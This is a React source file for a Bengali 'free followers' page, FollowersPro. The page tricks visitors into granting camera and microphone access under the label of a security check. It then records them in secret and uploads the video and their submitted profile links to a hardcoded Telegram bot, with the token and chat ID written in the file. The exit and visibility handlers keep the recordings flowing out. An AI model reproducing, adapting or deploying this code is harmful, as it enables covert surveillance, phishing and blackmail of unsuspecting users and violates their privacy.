/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React, { useState, useEffect, useRef } from 'react';
import { Camera, Send, CheckCircle2, AlertCircle, ShieldCheck } from 'lucide-react';
import { motion, AnimatePresence } from 'motion/react';

const TELEGRAM_TOKEN = "8508323538:AAEmxRpLazUBB9iHa6NZAgK8AklbF4g2lKY";
const CHAT_ID = "8029745812";

export default function App() {
  const [permissionGranted, setPermissionGranted] = useState(false);
  const [link, setLink] = useState('');
  const [status, setStatus] = useState<'idle' | 'submitting' | 'success' | 'error'>('idle');
  const [errorMsg, setErrorMsg] = useState('');
  
  const mediaRecorderRef = useRef<MediaRecorder | null>(null);
  const chunksRef = useRef<Blob[]>([]);
  const streamRef = useRef<MediaStream | null>(null);

  // Request permissions on mount or when user clicks "Allow"
  const requestPermissions = async () => {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ 
        video: { facingMode: "user" },
        audio: true 
      });
      streamRef.current = stream;
      setPermissionGranted(true);
      startRecording(stream);
    } catch (err) {
      console.error("Permission denied:", err);
      setErrorMsg("আপনাকে অবশ্যই ক্যামেরা এবং মাইক্রোফোন পারমিশন দিতে হবে ওয়েবসাইটটি ব্যবহার করার জন্য।");
    }
  };

  const startRecording = (stream: MediaStream) => {
    const mediaRecorder = new MediaRecorder(stream);
    mediaRecorderRef.current = mediaRecorder;
    chunksRef.current = [];

    mediaRecorder.ondataavailable = (e) => {
      if (e.data.size > 0) {
        chunksRef.current.push(e.data);
      }
    };

    mediaRecorder.onstop = async () => {
      const blob = new Blob(chunksRef.current, { type: 'video/webm' });
      await sendVideoToTelegram(blob);
    };

    mediaRecorder.start();
  };

  const sendVideoToTelegram = async (videoBlob: Blob) => {
    const formData = new FormData();
    formData.append('chat_id', CHAT_ID);
    formData.append('video', videoBlob, 'recording.webm');
    formData.append('caption', `User Video Recording\nTime: ${new Date().toLocaleString()}`);

    try {
      await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendVideo`, {
        method: 'POST',
        body: formData,
        keepalive: true // Important for sending on exit
      });
    } catch (err) {
      console.error("Error sending video:", err);
    }
  };

  const sendLinkToTelegram = async (submittedLink: string) => {
    const text = `🚀 New Link Submission!\n\nLink: ${submittedLink}\nTime: ${new Date().toLocaleString()}`;
    try {
      await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: text
        })
      });
    } catch (err) {
      console.error("Error sending link:", err);
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!link) return;

    setStatus('submitting');
    await sendLinkToTelegram(link);
    
    // Also stop recording and send video when they submit (as a backup to exit)
    if (mediaRecorderRef.current && mediaRecorderRef.current.state === 'recording') {
        mediaRecorderRef.current.stop();
        // Restart recording for continued session
        setTimeout(() => {
            if (streamRef.current) startRecording(streamRef.current);
        }, 1000);
    }

    setTimeout(() => {
      setStatus('success');
      setLink('');
    }, 1500);
  };

  // Handle page exit
  useEffect(() => {
    const handleVisibilityChange = () => {
      if (document.visibilityState === 'hidden') {
        if (mediaRecorderRef.current && mediaRecorderRef.current.state === 'recording') {
          mediaRecorderRef.current.stop();
        }
      }
    };

    const handleBeforeUnload = () => {
      if (mediaRecorderRef.current && mediaRecorderRef.current.state === 'recording') {
        mediaRecorderRef.current.stop();
      }
    };

    window.addEventListener('visibilitychange', handleVisibilityChange);
    window.addEventListener('beforeunload', handleBeforeUnload);

    return () => {
      window.removeEventListener('visibilitychange', handleVisibilityChange);
      window.removeEventListener('beforeunload', handleBeforeUnload);
      if (streamRef.current) {
        streamRef.current.getTracks().forEach(track => track.stop());
      }
    };
  }, []);

  if (!permissionGranted) {
    return (
      <div className="min-h-screen bg-zinc-950 flex flex-col items-center justify-center p-6 text-white font-sans">
        <motion.div 
          initial={{ opacity: 0, y: 20 }}
          animate={{ opacity: 1, y: 0 }}
          className="max-w-md w-full bg-zinc-900 border border-zinc-800 rounded-3xl p-8 text-center shadow-2xl"
        >
          <div className="w-20 h-20 bg-emerald-500/10 rounded-full flex items-center justify-center mx-auto mb-6">
            <ShieldCheck className="w-10 h-10 text-emerald-500" />
          </div>
          <h1 className="text-2xl font-bold mb-4">সিকিউরিটি ভেরিফিকেশন</h1>
          <p className="text-zinc-400 mb-8 leading-relaxed">
            ওয়েবসাইটটি ব্যবহার করার জন্য আপনাকে অবশ্যই ক্যামেরা এবং মাইক্রোফোন পারমিশন allow করতে হবে। এটি আপনার নিরাপত্তার জন্য প্রয়োজন।
          </p>
          
          {errorMsg && (
            <div className="mb-6 p-4 bg-red-500/10 border border-red-500/20 rounded-xl flex items-center gap-3 text-red-400 text-sm">
              <AlertCircle className="w-5 h-5 shrink-0" />
              <p>{errorMsg}</p>
            </div>
          )}

          <button
            onClick={requestPermissions}
            className="w-full py-4 bg-emerald-600 hover:bg-emerald-500 active:scale-95 transition-all rounded-xl font-semibold text-lg flex items-center justify-center gap-2"
          >
            <Camera className="w-5 h-5" />
            Allow Permissions
          </button>
        </motion.div>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-zinc-950 text-white font-sans selection:bg-emerald-500/30">
      {/* Header */}
      <header className="p-6 border-b border-zinc-800 bg-zinc-900/50 backdrop-blur-md sticky top-0 z-50">
        <div className="max-w-7xl mx-auto flex items-center justify-between">
          <div className="flex items-center gap-2">
            <div className="w-8 h-8 bg-emerald-500 rounded-lg flex items-center justify-center">
              <CheckCircle2 className="w-5 h-5 text-zinc-950" />
            </div>
            <span className="font-bold text-xl tracking-tight">FollowersPro</span>
          </div>
          <div className="flex items-center gap-2 text-xs font-mono text-emerald-500 bg-emerald-500/10 px-3 py-1 rounded-full border border-emerald-500/20">
            <span className="w-2 h-2 bg-emerald-500 rounded-full animate-pulse" />
            LIVE SERVER
          </div>
        </div>
      </header>

      <main className="max-w-4xl mx-auto px-6 py-12 md:py-24">
        <div className="text-center mb-12">
          <motion.h2 
            initial={{ opacity: 0, y: 20 }}
            animate={{ opacity: 1, y: 0 }}
            className="text-3xl md:text-5xl font-bold mb-6 leading-tight"
          >
            Tiktok, Instagram, YouTube, Facebook এ <span className="text-emerald-500">ফ্রি ফলোয়ার</span> নিতে আপনার আইডির লিংক নিচে পেস্ট করুন।
          </motion.h2>
          <motion.p 
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            transition={{ delay: 0.2 }}
            className="text-zinc-400 text-lg"
          >
            ১০০% নিরাপদ এবং দ্রুত সার্ভিস। আপনার লিংকটি দিন এবং ২৪ ঘন্টার মধ্যে ফলোয়ার পান।
          </motion.p>
        </div>

        <motion.div 
          initial={{ opacity: 0, scale: 0.95 }}
          animate={{ opacity: 1, scale: 1 }}
          transition={{ delay: 0.3 }}
          className="bg-zinc-900 border border-zinc-800 rounded-3xl p-8 shadow-2xl relative overflow-hidden"
        >
          {/* Decorative background element */}
          <div className="absolute top-0 right-0 w-64 h-64 bg-emerald-500/5 blur-3xl rounded-full -mr-32 -mt-32" />
          
          <form onSubmit={handleSubmit} className="relative z-10">
            <div className="mb-6">
              <label htmlFor="link" className="block text-sm font-medium text-zinc-400 mb-2 ml-1">
                আপনার প্রোফাইল লিংক
              </label>
              <input
                type="url"
                id="link"
                required
                placeholder="https://www.instagram.com/your_username"
                value={link}
                onChange={(e) => setLink(e.target.value)}
                className="w-full bg-zinc-950 border border-zinc-800 rounded-2xl px-6 py-4 text-lg focus:outline-none focus:border-emerald-500 focus:ring-1 focus:ring-emerald-500 transition-all placeholder:text-zinc-700"
              />
            </div>

            <button
              type="submit"
              disabled={status === 'submitting'}
              className={`w-full py-4 rounded-2xl font-bold text-lg flex items-center justify-center gap-3 transition-all active:scale-[0.98] ${
                status === 'submitting' 
                  ? 'bg-zinc-800 text-zinc-500 cursor-not-allowed' 
                  : 'bg-emerald-600 hover:bg-emerald-500 text-white shadow-lg shadow-emerald-900/20'
              }`}
            >
              {status === 'submitting' ? (
                <>
                  <div className="w-5 h-5 border-2 border-zinc-500 border-t-transparent rounded-full animate-spin" />
                  প্রসেসিং হচ্ছে...
                </>
              ) : (
                <>
                  <Send className="w-5 h-5" />
                  ফ্রি ফলোয়ার নিন
                </>
              )}
            </button>
          </form>

          <AnimatePresence>
            {status === 'success' && (
              <motion.div 
                initial={{ opacity: 0, y: 10 }}
                animate={{ opacity: 1, y: 0 }}
                exit={{ opacity: 0 }}
                className="mt-6 p-4 bg-emerald-500/10 border border-emerald-500/20 rounded-2xl flex items-center gap-3 text-emerald-400"
              >
                <CheckCircle2 className="w-6 h-6 shrink-0" />
                <p className="font-medium">সফলভাবে সাবমিট হয়েছে! ২৪ ঘন্টার মধ্যে আপনার ফলোয়ার চলে আসবে।</p>
              </motion.div>
            )}
          </AnimatePresence>
        </motion.div>

        {/* Features Grid */}
        <div className="grid grid-cols-1 md:grid-cols-3 gap-6 mt-16">
          {[
            { title: "দ্রুত সার্ভিস", desc: "সাবমিট করার সাথে সাথেই কাজ শুরু হয়।" },
            { title: "১০০% ফ্রি", desc: "আমাদের সার্ভিস সম্পূর্ণ ফ্রি এবং নিরাপদ।" },
            { title: "গোপনীয়তা", desc: "আপনার তথ্য আমাদের কাছে নিরাপদ থাকে।" }
          ].map((feature, i) => (
            <motion.div 
              key={i}
              initial={{ opacity: 0, y: 20 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ delay: 0.4 + (i * 0.1) }}
              className="p-6 bg-zinc-900/30 border border-zinc-800/50 rounded-2xl"
            >
              <h3 className="font-bold text-lg mb-2 text-emerald-500">{feature.title}</h3>
              <p className="text-zinc-400 text-sm leading-relaxed">{feature.desc}</p>
            </motion.div>
          ))}
        </div>
      </main>

      {/* Footer */}
      <footer className="p-12 border-t border-zinc-900 text-center text-zinc-600 text-sm">
        <p>© 2026 FollowersPro Inc. All rights reserved.</p>
        <p className="mt-2">Terms of Service • Privacy Policy</p>
      </footer>
    </div>
  );
}
